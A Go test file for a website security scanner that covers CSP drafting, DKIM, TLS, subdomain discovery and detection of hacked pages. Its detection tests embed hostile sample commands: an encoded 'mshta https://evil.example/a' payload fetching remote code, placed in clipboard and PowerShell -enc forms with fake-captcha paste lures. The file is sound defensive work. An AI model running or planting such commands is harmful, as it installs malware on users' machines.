package scan

import (
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"net/http"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

// Problems that turned up when Outpost checked real client sites.

const client = "client.com"

// clientSite answers for client.com. head is added to every answer.
func clientSite(t *testing.T, head map[string]string, pages map[string]string) *lab {
	l := newLab(t)
	l.records[client+" 6"] = "ns1. host. 1 2 3 4 5"
	l.serve(client, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		for k, v := range head {
			w.Header().Set(k, v)
		}
		body, ok := pages[r.URL.Path]
		if !ok {
			w.WriteHeader(404)
		}
		if w.Header().Get("Content-Type") == "" && !strings.Contains(r.URL.Path, ".") {
			w.Header().Set("Content-Type", "text/html")
		}
		fmt.Fprint(w, strings.ReplaceAll(body, "NONCE", nonce()))
	}), nil, &tls.Config{Certificates: []tls.Certificate{l.leaf(client, time.Hour, 80*24*time.Hour)}})
	return l
}

func TestDraftPolicyAllowsWhatThePageUses(t *testing.T) {
	menu := "\r\ndocument.querySelector('#menu').onclick = () => {} // ✓ <!-- not a comment -->\r\n"
	l := clientSite(t, nil, map[string]string{
		"/": `<!doctype html><html><head><!-- <script>old()</script> --><link rel="stylesheet" href="/site.css"><link href="https://fonts.googleapis.com/css2?family=Inter" rel="stylesheet">
<style>@font-face{font-family:"Inter";src:url(/cf-fonts/v/inter/5.0.16/latin/wght/normal.woff2)} .hero{background:url('https://images.example-cdn.com/hero.jpg')}</style>
<script type="application/ld+json">{"@type":"Mosque","url":"https://ld.not-loaded.com/"}</script>
<script async src="https://www.googletagmanager.com/gtag/js?id=G-1"></script><script>` + menu + `</script><script>window.__CF$cv$params={r:'NONCE'};</script><script>var visit="NONCE"</script></head>
<body><button onclick="toggle(&quot;nav&quot;)">Menu</button><a href="https://www.instagram.com/client">Instagram</a>
<iframe src="https://maps.google.com/maps?q=x&output=embed"></iframe><form action="https://formspree.io/f/abc" method="post"></form>
<img srcset="https://img-one.com/a.jpg 1x, https://img-two.com/b.jpg 2x" src="data:image/gif;base64,R0lGOD"><script src="/site.js"></script></body></html>`,
		"/site.css": `@import url("https://use.typekit.net/x.css"); @font-face{src:url("https://type.example-cdn.com/a.woff2")}`,
		"/site.js": `const API = "https://api.prayer-times.com/v1", ig = "https://www.instagram.com/client", ns = "http://www.w3.org/2000/svg";
fetch(API + "/today"); fetch("https:\/\/direct.example-api.com/x"); const s = document.createElement("script"); s.src = "https://cdn.widgets.com/w.js";
window.open("https://www.facebook.com/sharer.php"); const f = new FormData(form); new WebSocket("wss://live.example-api.com/s")`,
	})
	l.records["dangerous img-one.com"] = "yes" // only a picture, so it isn't a sign of a hack
	_, by := l.run(client)
	r := by["csp"]
	if r.State != Weak {
		t.Fatalf("%+v", r)
	}
	all := strings.Join(r.Fix, "\n")
	_, draft, _ := strings.Cut(all, "Report-Only: ")
	draft, _, _ = strings.Cut(draft, "`")
	rule := func(name string) string {
		for _, d := range strings.Split(draft, "; ") {
			if k, v, _ := strings.Cut(d, " "); k == name {
				return " " + v + " "
			}
		}
		return ""
	}
	for name, want := range map[string][]string{
		// The first is what Chrome computes for this script, with its line endings changed the way browsers do.
		"script-src":  {fingerprint(strings.ReplaceAll(menu, "\r\n", "\n")), "'unsafe-hashes'", fingerprint(`toggle("nav")`), "https://www.googletagmanager.com", "https://cdn.widgets.com"},
		"style-src":   {"'unsafe-inline'", "https://fonts.googleapis.com", "https://use.typekit.net"},
		"font-src":    {"'self'", "https://fonts.gstatic.com", "https://type.example-cdn.com"},
		"img-src":     {"data:", "https://img-one.com", "https://img-two.com", "https://images.example-cdn.com"},
		"frame-src":   {"https://maps.google.com", "https://www.google.com"},
		"form-action": {"https://formspree.io"},
		"connect-src": {"https://api.prayer-times.com", "https://direct.example-api.com", "wss://live.example-api.com", "https://formspree.io", "https://*.google-analytics.com"},
		"object-src":  {"'none'"}, "base-uri": {"'self'"}, "frame-ancestors": {"'self'"},
	} {
		for _, w := range want {
			if !strings.Contains(rule(name), " "+w+" ") {
				t.Errorf("%s should allow %s, but has%s", name, w, rule(name))
			}
		}
	}
	for _, no := range []string{"instagram", "not-loaded", "w3.org", "facebook", fingerprint("old()")} {
		if strings.Contains(draft, no) {
			t.Errorf("the draft allows %s, which the page never loads", no)
		}
	}
	if n := strings.Count(rule("script-src"), "'sha256-"); n != 2 {
		t.Errorf("%d fingerprints, want 2. Scripts that change on each visit can't have one:%s", n, rule("script-src"))
	}
	if strings.Contains(rule("script-src"), "'unsafe-inline'") || !strings.Contains(all, "2 small scripts in the page change on every visit") || !strings.Contains(all, "F12") {
		t.Errorf("%s", all)
	}
}

func TestEveryPolicyCounts(t *testing.T) {
	const full = `default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'`
	meta := func(p string) string { return `<meta http-equiv="Content-Security-Policy" content="` + p + `"><p>Hi` }
	for _, c := range []struct {
		name, header, page string
		csp, framing       State
		says               string
	}{
		{"a header for frames and the rest in the page", "frame-ancestors 'self'", meta(full), Holding, Holding, ""},
		{"only a header for frames", "frame-ancestors 'self'", "<p>Hi", Weak, Holding, "no script-src"},
		{"two in one header", "frame-ancestors 'none', " + full, "<p>Hi", Holding, Holding, ""},
		{"a loose one beside a strict one", "script-src * 'unsafe-inline'", meta(full), Holding, Weak, ""},
		{"both loose", "script-src 'self' 'unsafe-inline'; base-uri 'self'; object-src 'none'", meta("script-src 'unsafe-inline' https://a.com"), Weak, Weak, "unsafe-inline"},
		{"frames in the page only, which browsers ignore", "", meta(full + "; frame-ancestors 'self'"), Holding, Weak, ""},
		{"the kind Google recommends", "script-src 'nonce-abc' 'strict-dynamic' https: 'unsafe-inline'; object-src 'none'; base-uri 'none'", "<p>Hi", Holding, Weak, ""},
	} {
		head := map[string]string{}
		if c.header != "" {
			head["Content-Security-Policy"] = c.header
		}
		_, by := clientSite(t, head, map[string]string{"/": c.page}).run(client)
		if by["csp"].State != c.csp || by["framing"].State != c.framing || !strings.Contains(by["csp"].Proof, c.says) {
			t.Errorf("%s: policy %s (%s), framing %s", c.name, by["csp"].State, by["csp"].Proof, by["framing"].State)
		}
	}
}

func TestHiddenCommandsInAnyLanguage(t *testing.T) {
	const cmd = "mshta https://evil.example/a"
	wide := func(s string) string {
		var b []byte
		for _, u := range utf16.Encode([]rune(s)) {
			b = binary.LittleEndian.AppendUint16(b, u)
		}
		return base64.StdEncoding.EncodeToString(b)
	}
	for _, extra := range []string{"", " # ✅ I am not a robot", " # Potvrđujem da nisam robot", " # Ich bin kein Roboter, für Sie geprüft"} {
		for _, text := range []string{"navigator.clipboard.writeText(atob('" + base64.StdEncoding.EncodeToString([]byte(cmd+extra)) + "'))", "powershell -enc " + wide(cmd+extra), "powershell -enc " + wide("# ✅ OK\n"+cmd+extra)} {
			if does, hidden := Trap(text); !slices.ContainsFunc(does, func(d string) bool { return strings.Contains(d, "mshta") }) || !strings.Contains(hidden, cmd) {
				t.Errorf("missed the command with %q in %.60s: %q", extra, text, does)
			}
		}
	}
	if readable([]byte("\x89PNG\r\n\x1a\n\x00\x00")) != "" || readable([]byte("a\x00b\x1bc")) != "" || readable([]byte{0xC3, 0x28, 0xA0, 0xA1}) != "" {
		t.Error("a picture or a program was read as text")
	}
	for _, page := range []string{"Drücken Sie <b>Windows-Taste + R</b>, dann Strg + V und Enter", "Pritisnite Windows i R, zatim Ctrl i V", "Pulsa Windows y R, luego Ctrl y V", "Appuyez sur Windows et R puis Ctrl et V", "Press Win+R, then Ctrl+V"} {
		if !asksToPaste(page) {
			t.Errorf("missed %q", page)
		}
	}
	for _, page := range []string{"Fenster und Türen: Windows i razni modeli. Ctrl i sve ostalo", "We fit windows, y Roofing too. Control every Valve", "Windows et portes. R et V"} {
		if asksToPaste(page) {
			t.Errorf("false alarm on %q", page)
		}
	}
}

func TestSigningKeysMustBelongToTheSender(t *testing.T) {
	key := dkimRecord(t, 2048)
	for _, c := range []struct {
		name, mx, spf string
		keys          []string
		want          State
		says          string
	}{
		{"Cloudflare only forwards", "10 route1.mx.cloudflare.net.", "v=spf1 include:_spf.mx.cloudflare.net ~all", []string{"cf2024-1"}, Unknown, "forwards"},
		{"forwarded in, sent through Google", "10 route1.mx.cloudflare.net.", "v=spf1 include:_spf.google.com ~all", []string{"cf2024-1", "google"}, Holding, "google"},
		{"Google, with only a newsletter's key", "1 smtp.google.com.", "", []string{"k1"}, Unknown, "not to Google"},
		{"Google", "1 aspmx.l.google.com.", "", []string{"google", "k1"}, Holding, "google"},
		{"Microsoft with a plain name", "0 client-com.mail.protection.outlook.com.", "", []string{"default"}, Holding, "default"},
		{"its own mail server", "10 mail.client.com.", "", []string{"s1"}, Holding, "s1"},
		{"nothing found", "10 mail.client.com.", "", nil, Unknown, "guessing"},
	} {
		l := clientSite(t, nil, map[string]string{"/": "<p>Hi"})
		l.records[client+" 15"], l.records[client+" 16"] = c.mx, `"`+c.spf+`"`
		for _, k := range c.keys {
			l.records[k+"._domainkey."+client+" 16"] = key
		}
		_, by := l.run(client)
		if r := by["dkim"]; r.State != c.want || !strings.Contains(r.Proof+r.Why, c.says) {
			t.Errorf("%s: %s, %s%s", c.name, r.State, r.Proof, r.Why)
		}
	}
}

func TestPublishedAddressNeedsMail(t *testing.T) {
	scrambled := func(a string) string {
		b := []byte{0x5a}
		for _, c := range []byte(a) {
			b = append(b, c^0x5a)
		}
		return hex.EncodeToString(b)
	}
	for page, want := range map[string]State{
		`<a href="mailto:Info@client.com">Write to us</a>`:                                                             Gap,
		`<a href="/cdn-cgi/l/email-protection#` + scrambled("info@client.com") + `">[email&#160;protected]</a>`:        Gap,
		`<span class="__cf_email__" data-cfemail="` + scrambled("info@client.com") + `">[email&#160;protected]</span>`: Gap,
		`<input placeholder="info@client.com"><p>you@client.com, info@other.com`:                                       Unused,
		`<p>No address here`: Unused,
	} {
		l := clientSite(t, nil, map[string]string{"/": page})
		_, by := l.run(client)
		if r := by["mtasts"]; r.State != want || want == Gap && (!strings.Contains(r.Proof, "info@client.com") || r.Rank != 6) {
			t.Errorf("%s: %+v", page, r)
		}
		l.records[client+" 15"] = "10 mail.client.com."
		if _, by = l.run(client); by["mtasts"].State == Gap {
			t.Errorf("mail works, so there's nothing to report: %+v", by["mtasts"])
		}
	}
}

func TestASiteThatOnlyForwards(t *testing.T) {
	l := newLab(t)
	l.records[client+" 6"] = "ns1. host. 1 2 3 4 5"
	var suites []uint16
	for _, c := range append(tls.CipherSuites(), tls.InsecureCipherSuites()...) {
		suites = append(suites, c.ID)
	}
	away := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Cf-Ray", "abc-ORD")
		http.Redirect(w, r, "https://www.main-site.com/", 301)
	})
	l.serve(client, away, away, &tls.Config{Certificates: []tls.Certificate{l.leaf(client, time.Hour, 80*24*time.Hour)}, MinVersion: tls.VersionTLS10, CipherSuites: suites})
	rep, by := l.run(client)
	if r := by["tls"]; r.State != Weak || r.Where != "Cloudflare" {
		t.Errorf("the redirect shows that the site is on Cloudflare: %+v", r)
	}
	if rep.SentTo != "main-site.com" {
		t.Errorf("sent to %q", rep.SentTo)
	}
}

func TestSmallAdvice(t *testing.T) {
	form := `<form><input type="email" name="email"></form>`
	for link, want := range map[string]State{`<a href="/privatnost">Politika privatnosti</a>`: Holding, `<a href="/politica">Política de privacidad</a>`: Holding, `<a href="/politique">Politique de confidentialité</a>`: Holding, `<a href="/o-nama">O nama</a>`: Weak} {
		_, by := clientSite(t, map[string]string{"X-Github-Request-Id": "1"}, map[string]string{"/": form + link}).run(client)
		if by["privacy"].State != want {
			t.Errorf("%s: %+v", link, by["privacy"])
		}
		if !strings.Contains(strings.Join(by["contact"].Fix, " "), ".nojekyll") {
			t.Errorf("GitHub Pages needs one more file: %q", by["contact"].Fix)
		}
	}
}

func TestLiveSubdomainsAreNamed(t *testing.T) {
	l := clientSite(t, nil, map[string]string{"/": "<p>Hi"})
	conf := &tls.Config{Certificates: []tls.Certificate{l.leaf(client, time.Hour, 80*24*time.Hour)}}
	l.serve("donate."+client, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "Give") }), nil, conf)
	l.serve("member."+client, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "Members") }), nil, conf)
	l.serve("web."+client, http.RedirectHandler("https://www."+client+"/", 301), nil, conf)
	l.serve("api."+client, http.NotFoundHandler(), nil, conf)
	delete(l.json, "https://api.certspotter.com/")
	tries := 0
	n := l.net()
	n.services = roundTrip(func(r *http.Request) (*http.Response, error) {
		if r.URL.Host == "crt.sh" {
			if tries++; tries == 2 { // busy the first time
				l.json["https://crt.sh/"] = `[{"name_value":"client.com\nodd-one.client.com"}]`
			}
		}
		return l.RoundTrip(r)
	})
	rep, err := run(context.Background(), Options{Host: client}, n)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(rep.Live, []string{"donate." + client, "member." + client}) {
		t.Errorf("%q", rep.Live)
	}
	r := rep.Results[slices.IndexFunc(rep.Results, func(r Result) bool { return r.ID == "subdomains" })]
	if tries != 2 || r.State != Holding || !strings.Contains(r.Proof, "donate."+client) {
		t.Errorf("%d tries, %+v", tries, r)
	}
}

type roundTrip func(*http.Request) (*http.Response, error)

func (f roundTrip) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestNoDraftWhileASiteLooksHacked(t *testing.T) {
	for name, page := range map[string]string{
		"hidden code":      `<script>eval(atob("YWxlcnQoMSk="))</script>`,
		"a fake check":     `<script>navigator.clipboard.writeText("mshta https://evil.example/a")</script>`,
		"a dangerous site": `<script src="https://cdn.bad-host.com/x.js"></script>`,
		"nothing wrong":    `<script>var menu = 1</script>`,
	} {
		l := clientSite(t, nil, map[string]string{"/": page})
		l.records["dangerous cdn.bad-host.com"] = "yes"
		_, by := l.run(client)
		if drafted := strings.Contains(strings.Join(by["csp"].Fix, " "), "Report-Only"); drafted != (name == "nothing wrong") {
			t.Errorf("%s: drafted a policy: %v", name, drafted)
		}
	}
}
